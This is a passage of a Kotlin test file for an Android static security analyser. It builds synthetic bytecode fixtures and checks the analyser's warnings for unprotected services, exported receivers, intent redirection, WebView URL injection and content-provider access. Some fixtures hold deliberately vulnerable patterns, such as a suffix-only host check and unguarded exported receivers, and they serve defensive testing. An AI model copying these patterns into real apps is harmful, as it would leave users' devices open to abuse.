                    AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        3,
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 0, 0, 0, 0, 0, 0, getCallingUid),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 1, 0, 0, 0, 0, isGoogleSigned),
                            ImmutableInstruction11n(Opcode.CONST_4, 0, 1),
                            ImmutableInstruction11x(Opcode.RETURN, 0)
                        ),
                        null, null
                    )
                )
            )
        )
        val delegateBuilder = ImmutableClassDef(
            "Lcom/test/DelegateBuilder;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;",
            null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/DelegateBuilder;", "build", emptyList(), "Lcom/test/DelegateBinder;",
                    AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        2,
                        listOf(
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Lcom/test/DelegateBinder;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 0, 0, 0, 0, 0, binderInit),
                            ImmutableInstruction11x(Opcode.RETURN_OBJECT, 0)
                        ),
                        null, null
                    )
                )
            )
        )
        val boundGuardedService = ImmutableClassDef(
            "Lcom/test/BoundGuardedService;", AccessFlags.PUBLIC.value, "Landroid/app/Service;",
            null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/BoundGuardedService;", "onCreate", emptyList(), "V",
                    AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        3,
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 1, 0, 0, 0, 0, buildRef),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction22c(Opcode.IPUT_OBJECT, 0, 2, delegateField),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/BoundGuardedService;", "onBind", listOf(ImmutableMethodParameter("Landroid/content/Intent;", null, null)), "Landroid/os/IBinder;",
                    AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        3,
                        listOf(
                            ImmutableInstruction22c(Opcode.IGET_OBJECT, 0, 1, delegateField),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 0, 0, 0, 0, 0, asBinderRef),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction11x(Opcode.RETURN_OBJECT, 0)
                        ),
                        null, null
                    )
                )
            )
        )
        val openStartService = ImmutableClassDef(
            "Lcom/test/OpenStartService;", AccessFlags.PUBLIC.value, "Landroid/app/Service;",
            null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/OpenStartService;", "onStartCommand", emptyList(), "I",
                    AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        2,
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 1, 0, 0, 0, 0, objHashCode),
                            ImmutableInstruction11n(Opcode.CONST_4, 0, 1),
                            ImmutableInstruction11x(Opcode.RETURN, 0)
                        ),
                        null, null
                    )
                )
            )
        )

        val classes = buildDexClasses(delegateBinder, delegateBuilder, boundGuardedService, openStartService)
        val hierarchy = classes.mapValues { (_, c) -> c.superclass ?: "Ljava/lang/Object;" }
        val analyzer = ComponentAccessAnalyzer(testEngine(classes, hierarchy))

        val manifest = ManifestAnalysis(
            packageName = "com.test",
            activities = emptyList(),
            services = listOf(
                ExportedComponent("com.test.BoundGuardedService", true, null, emptyList()),
                ExportedComponent("com.test.OpenStartService", true, null, emptyList())
            ),
            receivers = emptyList(),
            providers = emptyList(),
            customPermissions = emptyList()
        )

        val pBound = analyzer.analyzeService(manifest.services[0], manifest)!!
        assertThat(pBound.hasBindEntry).isTrue()
        assertThat(pBound.isBindGuarded).isTrue()
        assertThat(pBound.unguardedEntries).isEmpty()

        val pOpen = analyzer.analyzeService(manifest.services[1], manifest)!!
        assertThat(pOpen.hasStartEntry).isTrue()
        assertThat(pOpen.unguardedEntries).containsExactly("onStartCommand")

        val warnings = SecurityAnalyzer().analyze(
            manifest = manifest,
            dex = DexAnalysis(
                packageName = "com.test",
                contentProviderUris = emptyList(),
                intentExtras = emptyList(),
                fileProviderPaths = emptyList(),
                rawContentUriStrings = emptyList()
            ),
            dexPatterns = emptyList(),
            serviceAccessProfiles = mapOf(
                "com.test.BoundGuardedService" to pBound,
                "com.test.OpenStartService" to pOpen
            )
        )
        assertThat(warnings.map { "${it.severity}:${it.category}:${it.componentName}" })
            .containsExactly("MEDIUM:UNPROTECTED_SERVICE:com.test.OpenStartService")
    }

    @Test
    fun `DynamicReceiverExtractor and ComponentAccessAnalyzer isolate R8 merged cases and reject self-permission checks`() {
        val brInit = ImmutableMethodReference("Landroid/content/BroadcastReceiver;", "<init>", emptyList(), "V")
        val mergedInit = ImmutableMethodReference("Lg0/MergedRecv;", "<init>", listOf("I", "Ljava/lang/Object;"), "V")
        val mergedIdField = ImmutableFieldReference("Lg0/MergedRecv;", "a", "I")
        val filterInit = ImmutableMethodReference("Landroid/content/IntentFilter;", "<init>", listOf("Ljava/lang/String;"), "V")
        val regRecvFlags = ImmutableMethodReference(
            "Landroid/content/Context;", "registerReceiver",
            listOf("Landroid/content/BroadcastReceiver;", "Landroid/content/IntentFilter;", "I"),
            "Landroid/content/Intent;"
        )
        val getAction = ImmutableMethodReference("Landroid/content/Intent;", "getAction", emptyList(), "Ljava/lang/String;")
        val getStringExtra = ImmutableMethodReference(
            "Landroid/content/Intent;", "getStringExtra", listOf("Ljava/lang/String;"), "Ljava/lang/String;"
        )
        val checkPermCtx = ImmutableMethodReference(
            "Landroid/content/Context;", "checkPermission", listOf("Ljava/lang/String;", "I", "I"), "I"
        )
        val getSentFromUid = ImmutableMethodReference(
            "Landroid/content/BroadcastReceiver;", "getSentFromUid", emptyList(), "I"
        )
        val checkSigs = ImmutableMethodReference(
            "Landroid/content/pm/PackageManager;", "checkSignatures", listOf("I", "I"), "I"
        )
        val fieldA = ImmutableFieldReference("Lcom/test/HostA;", "mRecv", "Landroid/content/BroadcastReceiver;")
        val fieldB = ImmutableFieldReference("Lcom/test/HostB;", "mRecv", "Lg0/MergedRecv;")

        // R8 merged receiver: case 0 reads Intent.getStringExtra("payload"), default (case 1) only reads Intent.getAction()
        val mergedRecvClass = ImmutableClassDef(
            "Lg0/MergedRecv;", AccessFlags.PUBLIC.value, "Landroid/content/BroadcastReceiver;",
            null, null, null,
            listOf(ImmutableField("Lg0/MergedRecv;", "a", "I", AccessFlags.PUBLIC.value, null, null, null)),
            listOf(
                ImmutableMethod(
                    "Lg0/MergedRecv;", "<init>",
                    listOf(ImmutableMethodParameter("I", null, null), ImmutableMethodParameter("Ljava/lang/Object;", null, null)),
                    "V", AccessFlags.PUBLIC.value or AccessFlags.CONSTRUCTOR.value, null, null,
                    ImmutableMethodImplementation(
                        3,
                        listOf(
                            ImmutableInstruction22c(Opcode.IPUT, 1, 0, mergedIdField),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 0, 0, 0, 0, 0, brInit),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lg0/MergedRecv;", "onReceive",
                    listOf(
                        ImmutableMethodParameter("Landroid/content/Context;", null, null),
                        ImmutableMethodParameter("Landroid/content/Intent;", null, null)
                    ),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        5,
                        listOf(
                            // idx 0 (addr 0, 2u): iget v0, p0(v2), Lg0/MergedRecv;->a:I
                            ImmutableInstruction22c(Opcode.IGET, 0, 2, mergedIdField),
                            // idx 1 (addr 2, 2u): if-eqz v0, +7 -> addr 9 (idx 5: case 0)
                            ImmutableInstruction21t(Opcode.IF_EQZ, 0, 7),
                            // idx 2..4 (addr 4..8): default / case 1 — action-only!
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 4, 0, 0, 0, 0, getAction),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
                            ImmutableInstruction10x(Opcode.RETURN_VOID),
                            // idx 5..8 (addr 9..15): case 0 — reads Intent extra!
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("payload")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 4, 1, 0, 0, 0, getStringExtra),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        // HostA stores new MergedRecv(0, this) into BroadcastReceiver-typed field mRecv -> registers RECEIVER_EXPORTED
        val hostA = ImmutableClassDef(
            "Lcom/test/HostA;", AccessFlags.PUBLIC.value, "Landroid/app/Activity;",
            null, null, null,
            listOf(ImmutableField("Lcom/test/HostA;", "mRecv", "Landroid/content/BroadcastReceiver;", AccessFlags.PRIVATE.value, null, null, null)),
            listOf(
                ImmutableMethod(
                    "Lcom/test/HostA;", "<init>", emptyList(), "V",
                    AccessFlags.PUBLIC.value or AccessFlags.CONSTRUCTOR.value, null, null,
                    ImmutableMethodImplementation(
                        3,
                        listOf(
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Lg0/MergedRecv;")),
                            ImmutableInstruction11n(Opcode.CONST_4, 1, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 3, 0, 1, 2, 0, 0, mergedInit),
                            ImmutableInstruction22c(Opcode.IPUT_OBJECT, 0, 2, fieldA),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/HostA;", "onCreate", emptyList(), "V",
                    AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        5,
                        listOf(
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Landroid/content/IntentFilter;")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("com.test.PAYLOAD_ACTION")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 0, 1, 0, 0, 0, filterInit),
                            ImmutableInstruction22c(Opcode.IGET_OBJECT, 2, 4, fieldA),
                            ImmutableInstruction11n(Opcode.CONST_4, 3, 2), // RECEIVER_EXPORTED
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 4, 4, 2, 0, 3, 0, regRecvFlags),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        // HostB stores new MergedRecv(1, this) into MergedRecv-typed field mRecv -> registers RECEIVER_EXPORTED
        val hostB = ImmutableClassDef(
            "Lcom/test/HostB;", AccessFlags.PUBLIC.value, "Landroid/app/Service;",
            null, null, null,
            listOf(ImmutableField("Lcom/test/HostB;", "mRecv", "Lg0/MergedRecv;", AccessFlags.PRIVATE.value, null, null, null)),
            listOf(
                ImmutableMethod(
                    "Lcom/test/HostB;", "<init>", emptyList(), "V",
                    AccessFlags.PUBLIC.value or AccessFlags.CONSTRUCTOR.value, null, null,
                    ImmutableMethodImplementation(
                        3,
                        listOf(
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Lg0/MergedRecv;")),
                            ImmutableInstruction11n(Opcode.CONST_4, 1, 1),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 3, 0, 1, 2, 0, 0, mergedInit),
                            ImmutableInstruction22c(Opcode.IPUT_OBJECT, 0, 2, fieldB),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/HostB;", "onCreate", emptyList(), "V",
                    AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        5,
                        listOf(
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Landroid/content/IntentFilter;")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("com.test.TRIGGER_ONLY")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 0, 1, 0, 0, 0, filterInit),
                            ImmutableInstruction22c(Opcode.IGET_OBJECT, 2, 4, fieldB),
                            ImmutableInstruction11n(Opcode.CONST_4, 3, 2), // RECEIVER_EXPORTED
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 4, 4, 2, 0, 3, 0, regRecvFlags),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        // SelfPermRecv calls Context.checkPermission WITHOUT any caller-identity source -> must NOT count as runtime guard!
        val selfPermRecv = ImmutableClassDef(
            "Lcom/test/SelfPermRecv;", AccessFlags.PUBLIC.value, "Landroid/content/BroadcastReceiver;",
            null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/SelfPermRecv;", "onReceive",
                    listOf(
                        ImmutableMethodParameter("Landroid/content/Context;", null, null),
                        ImmutableMethodParameter("Landroid/content/Intent;", null, null)
                    ),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        5,
                        listOf(
                            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("android.permission.WRITE_EXTERNAL_STORAGE")),
                            ImmutableInstruction11n(Opcode.CONST_4, 1, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 4, 3, 0, 1, 1, 0, checkPermCtx),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        // SenderGuardedRecv calls getSentFromUid() + PackageManager.checkSignatures() -> MUST count as runtime guard!
        val senderGuardedRecv = ImmutableClassDef(
            "Lcom/test/SenderGuardedRecv;", AccessFlags.PUBLIC.value, "Landroid/content/BroadcastReceiver;",
            null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/SenderGuardedRecv;", "onReceive",
                    listOf(
                        ImmutableMethodParameter("Landroid/content/Context;", null, null),
                        ImmutableMethodParameter("Landroid/content/Intent;", null, null)
                    ),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        5,
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 2, 0, 0, 0, 0, getSentFromUid),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 1, 0, 0, 0, 0, checkSigs),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val classes = buildDexClasses(mergedRecvClass, hostA, hostB, selfPermRecv, senderGuardedRecv)
        val hierarchy = classes.mapValues { (_, c) -> c.superclass ?: "Ljava/lang/Object;" }
        val eng = testEngine(classes, hierarchy)

        val dynExtractor = DynamicReceiverExtractor(eng)
        dynExtractor.process(classes["Lcom/test/HostA;"]!!, emptyMap())
        dynExtractor.process(classes["Lcom/test/HostB;"]!!, emptyMap())
        val extracted = dynExtractor.getResults()

        val recA = extracted.first { it.registeringClass == "Lcom/test/HostA;" }
        val recB = extracted.first { it.registeringClass == "Lcom/test/HostB;" }
        assertThat(recA.receiverClass).isEqualTo("Lg0/MergedRecv;")
        assertThat(recA.receiverClassId).isEqualTo(0)
        assertThat(recB.receiverClass).isEqualTo("Lg0/MergedRecv;")
        assertThat(recB.receiverClassId).isEqualTo(1)

        val manifest = ManifestAnalysis("com.test", emptyList(), emptyList(), emptyList(), emptyList(), emptyList(), targetSdkVersion = 34)
        val accessAnalyzer = ComponentAccessAnalyzer(eng)

        val impactA = accessAnalyzer.analyzeDynamicReceiver(recA, manifest)!!
        val impactB = accessAnalyzer.analyzeDynamicReceiver(recB, manifest)!!
        assertThat(impactA.readsIncomingPayload).isTrue()
        assertThat(impactB.readsIncomingPayload).isFalse()

        val recSelf = DynamicReceiverInfo("Lcom/test/SelfPermRecv;", listOf("com.test.SELF"), isExported = true, registeringClass = "Lcom/test/HostC;")
        val recGuarded = DynamicReceiverInfo("Lcom/test/SenderGuardedRecv;", listOf("com.test.GUARDED"), isExported = true, registeringClass = "Lcom/test/HostD;")
        val impactSelf = accessAnalyzer.analyzeDynamicReceiver(recSelf, manifest)!!
        val impactGuarded = accessAnalyzer.analyzeDynamicReceiver(recGuarded, manifest)!!
        assertThat(impactSelf.hasRuntimeGuard).isFalse()
        assertThat(impactGuarded.hasRuntimeGuard).isTrue()

        val allRecs = listOf(recA, recB, recSelf, recGuarded)
        val impactMap = allRecs.mapNotNull { r ->
            ComponentAccessAnalyzer.dynamicReceiverKey(r)?.let { k ->
                accessAnalyzer.analyzeDynamicReceiver(r, manifest)?.let { k to it }
            }
        }.toMap()

        val warnings = SecurityAnalyzer().analyze(
            manifest = manifest,
            dex = DexAnalysis(
                packageName = "com.test",
                contentProviderUris = emptyList(),
                intentExtras = emptyList(),
                fileProviderPaths = emptyList(),
                rawContentUriStrings = emptyList(),
                dynamicReceivers = allRecs
            ),
            dexPatterns = emptyList(),
            dynamicReceiverImpacts = impactMap
        )
        assertThat(warnings.map { "${it.severity}:${it.componentName}" }).containsExactly(
            "HIGH:com.test.HostA",
            "MEDIUM:com.test.HostB",
            "MEDIUM:com.test.HostC"
        )
    }

    @Test
    fun `SecurityPatternDetector tracks D8 passthrough helpers broken endsWith host check and internal tainted transitions`() {
        // 1. D8 synthetic passthrough helper $$ExternalSyntheticBackport0.m(Object, Object) returning p0/p1
        val helperClass = ImmutableClassDef(
            "Lcom/test/LoginActivity\$\$ExternalSyntheticBackport0;",
            AccessFlags.PUBLIC.value, "Ljava/lang/Object;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/LoginActivity\$\$ExternalSyntheticBackport0;", "m",
                    listOf(
                        ImmutableMethodParameter("Ljava/lang/Object;", null, null),
                        ImmutableMethodParameter("Ljava/lang/Object;", null, null)
                    ),
                    "Ljava/lang/Object;", AccessFlags.PUBLIC.value or AccessFlags.STATIC.value, null, null,
                    ImmutableMethodImplementation(
                        2,
                        listOf(
                            // idx 0 (addr 0, 2u): if-eqz v0, +3 -> addr 3 (idx 2)
                            ImmutableInstruction21t(Opcode.IF_EQZ, 0, 3),
                            // idx 1 (addr 2, 1u): return-object v0
                            ImmutableInstruction11x(Opcode.RETURN_OBJECT, 0),
                            // idx 2 (addr 3, 1u): return-object v1
                            ImmutableInstruction11x(Opcode.RETURN_OBJECT, 1)
                        ),
                        null, null
                    )
                )
            )
        )
        val classes = buildDexClasses(helperClass)
        val helperRef = ImmutableMethodReference(
            "Lcom/test/LoginActivity\$\$ExternalSyntheticBackport0;", "m",
            listOf("Ljava/lang/Object;", "Ljava/lang/Object;"), "Ljava/lang/Object;"
        )
        val getIntentRef = ImmutableMethodReference("Landroid/app/Activity;", "getIntent", emptyList(), "Landroid/content/Intent;")
        val getParcelableRef = ImmutableMethodReference(
            "Landroid/content/Intent;", "getParcelableExtra", listOf("Ljava/lang/String;"), "Landroid/os/Parcelable;"
        )
        val startActivityRef = ImmutableMethodReference(
            "Landroid/app/Activity;", "startActivity", listOf("Landroid/content/Intent;"), "V"
        )

        val redirectInstrs = listOf(
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 4, 0, 0, 0, 0, getIntentRef),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("redirect_intent")),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 1, 0, 0, 0, getParcelableRef),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 2),
            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 2, 3, 0, 0, 0, helperRef),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 2),
            ImmutableInstruction21c(Opcode.CHECK_CAST, 2, ImmutableTypeReference("Landroid/content/Intent;")),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 4, 2, 0, 0, 0, startActivityRef),
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )
        val d1 = SecurityPatternDetector(testEngine(classes))
        d1.processMethod("Lcom/test/LoginActivity;", "onLoginFinished", redirectInstrs, isProvider = false)
        assertThat(d1.getResults().map { it.category }).contains("INTENT_REDIRECTION")

        // 2. WebView URL injection: broken endsWith("example.com") MUST fire, while leading-dot endsWith(".example.com") MUST suppress
        val getStringExtra = ImmutableMethodReference(
            "Landroid/content/Intent;", "getStringExtra", listOf("Ljava/lang/String;"), "Ljava/lang/String;"
        )
        val uriParse = ImmutableMethodReference("Landroid/net/Uri;", "parse", listOf("Ljava/lang/String;"), "Landroid/net/Uri;")
        val uriGetHost = ImmutableMethodReference("Landroid/net/Uri;", "getHost", emptyList(), "Ljava/lang/String;")
        val strEndsWith = ImmutableMethodReference("Ljava/lang/String;", "endsWith", listOf("Ljava/lang/String;"), "Z")
        val loadUrl = ImmutableMethodReference("Landroid/webkit/WebView;", "loadUrl", listOf("Ljava/lang/String;"), "V")

        fun buildWebViewInstrs(hostSuffix: String) = listOf(
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 5, 0, 0, 0, 0, getIntentRef),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("url")),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 1, 0, 0, 0, getStringExtra),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 2),
            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 1, 2, 0, 0, 0, 0, uriParse),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 3),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 3, 0, 0, 0, 0, uriGetHost),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 3),
            ImmutableInstruction21c(Opcode.CONST_STRING, 4, ImmutableStringReference(hostSuffix)),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 3, 4, 0, 0, 0, strEndsWith),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 1, 2, 0, 0, 0, loadUrl),
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )
        val dBroken = SecurityPatternDetector(testEngine())
        dBroken.processMethod("Lcom/test/WebAct;", "onCreate", buildWebViewInstrs("example.com"), isProvider = false)
        assertThat(dBroken.getResults().map { it.category }).contains("WEBVIEW_URL_INJECTION")

        val dSafe = SecurityPatternDetector(testEngine())
        dSafe.processMethod("Lcom/test/WebAct;", "onCreate", buildWebViewInstrs(".example.com"), isProvider = false)
        assertThat(dSafe.getResults().map { it.category }).doesNotContain("WEBVIEW_URL_INJECTION")

        // 3. Intra-app tainted transition: DeeplinkActivity extracts uri.getQueryParameter("url") -> Intent(this, InternalWebViewActivity)
        val getQueryParam = ImmutableMethodReference(
            "Landroid/net/Uri;", "getQueryParameter", listOf("Ljava/lang/String;"), "Ljava/lang/String;"
        )
        val intentCtxClsInit = ImmutableMethodReference(
            "Landroid/content/Intent;", "<init>", listOf("Landroid/content/Context;", "Ljava/lang/Class;"), "V"
        )
        val putExtraStr = ImmutableMethodReference(
            "Landroid/content/Intent;", "putExtra", listOf("Ljava/lang/String;", "Ljava/lang/String;"), "Landroid/content/Intent;"
        )
        val transitionInstrs = listOf(
            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("url")),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 5, 0, 0, 0, 0, getQueryParam),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 2, ImmutableTypeReference("Landroid/content/Intent;")),
            ImmutableInstruction21c(Opcode.CONST_CLASS, 3, ImmutableTypeReference("Lcom/test/InternalWebView;")),
            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 3, 2, 4, 3, 0, 0, intentCtxClsInit),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 2, 0, 1, 0, 0, putExtraStr),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 4, 2, 0, 0, 0, startActivityRef),
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )
        val dTrans = SecurityPatternDetector(testEngine())
        dTrans.processMethod("Lcom/test/DeeplinkAct;", "handleUri", transitionInstrs, isProvider = false)
        assertThat(dTrans.getInternalTaintedTransitions())
            .contains("Lcom/test/DeeplinkAct;" to "Lcom/test/InternalWebView;")
    }

    @Test
    fun `ContentProviderCallExtractor extracts null-projection query and openInputStream insert URI operations`() {
        val uriParse = ImmutableMethodReference("Landroid/net/Uri;", "parse", listOf("Ljava/lang/String;"), "Landroid/net/Uri;")
        val crQuery = ImmutableMethodReference(
            "Landroid/content/ContentResolver;", "query",
            listOf("Landroid/net/Uri;", "[Ljava/lang/String;", "Ljava/lang/String;", "[Ljava/lang/String;", "Ljava/lang/String;"),
            "Landroid/database/Cursor;"
        )
        val crOpenInput = ImmutableMethodReference(
            "Landroid/content/ContentResolver;", "openInputStream",
            listOf("Landroid/net/Uri;"), "Ljava/io/InputStream;"
        )
        val crInsert = ImmutableMethodReference(
            "Landroid/content/ContentResolver;", "insert",
            listOf("Landroid/net/Uri;", "Landroid/content/ContentValues;"), "Landroid/net/Uri;"
        )

        val clientClass = ImmutableClassDef(
            "Lcom/test/ProviderClient;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/ProviderClient;", "accessPeer",
                    listOf(
                        ImmutableMethodParameter("Landroid/content/ContentResolver;", null, null),
                        ImmutableMethodParameter("Landroid/content/ContentValues;", null, null)
                    ),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        10,
                        listOf(
                            // v0 = cr, v1 = uri, v2..v5 = 0 (null)
                            ImmutableInstruction12x(Opcode.MOVE_OBJECT, 0, 8),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 6, ImmutableStringReference("content://com.peer.auth/items")),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 1, 6, 0, 0, 0, 0, uriParse),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
                            ImmutableInstruction11n(Opcode.CONST_4, 2, 0),
                            ImmutableInstruction11n(Opcode.CONST_4, 3, 0),
                            ImmutableInstruction11n(Opcode.CONST_4, 4, 0),
                            ImmutableInstruction11n(Opcode.CONST_4, 5, 0),
                            ImmutableInstruction3rc(Opcode.INVOKE_VIRTUAL_RANGE, 0, 6, crQuery),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 6, ImmutableStringReference("content://com.peer.auth/export")),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 1, 6, 0, 0, 0, 0, uriParse),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 1, 0, 0, 0, crOpenInput),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 0, 1, 9, 0, 0, crInsert),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val classes = buildDexClasses(clientClass)
        val extractor = ContentProviderCallExtractor(testEngine(classes))
        extractor.process(classes["Lcom/test/ProviderClient;"]!!, emptyMap())

        val ops = extractor.getQueryResults().map { "${it.operation}:${it.uri}" }
        assertThat(ops).containsExactly(
            "query:content://com.peer.auth/items",
            "openInputStream:content://com.peer.auth/export",
            "insert:content://com.peer.auth/export"
        )
    }

    @Test
    fun `SecurityAnalyzer analyzeCrossApp links symmetric custom actions dynamic receivers and sharedUserId peers`() {
        val manifestA = ManifestAnalysis(
            packageName = "com.suite.a",
            activities = listOf(ExportedComponent("com.suite.a.MainAct", true, null, emptyList())),
            services = emptyList(),
            receivers = emptyList(),
            providers = emptyList(),
            customPermissions = emptyList(),
            sharedUserId = "com.suite.shared"
        )
        val dexA = DexAnalysis(
            packageName = "com.suite.a",
            contentProviderUris = emptyList(),
            intentExtras = emptyList(),
            fileProviderPaths = emptyList(),
            rawContentUriStrings = emptyList(),
            outgoingIntents = listOf(
                com.droidprobe.app.data.model.OutgoingIntentInfo(
                    sourceClass = "Lcom/suite/a/Sender;",
                    sourceMethod = "notifyPeer",
                    launchMethod = "sendBroadcast",
                    action = "com.suite.b.ACTION_RELOAD"
                ),
                com.droidprobe.app.data.model.OutgoingIntentInfo(
                    sourceClass = "Lcom/suite/a/Sender;",
                    sourceMethod = "startInternal",
                    launchMethod = "startService",
                    targetPackage = "com.suite.b",
                    targetComponent = "com.suite.b.InternalService"
                )
            )
        )

        val manifestB = ManifestAnalysis(
            packageName = "com.suite.b",
            activities = emptyList(),
            services = listOf(ExportedComponent("com.suite.b.InternalService", false, null, emptyList())),
            receivers = emptyList(),
            providers = emptyList(),
            customPermissions = emptyList(),
            sharedUserId = "com.suite.shared",
            targetSdkVersion = 34
        )
        val dexB = DexAnalysis(
            packageName = "com.suite.b",
            contentProviderUris = emptyList(),
            intentExtras = emptyList(),
            fileProviderPaths = emptyList(),
            rawContentUriStrings = emptyList(),
            dynamicReceivers = listOf(
                DynamicReceiverInfo(
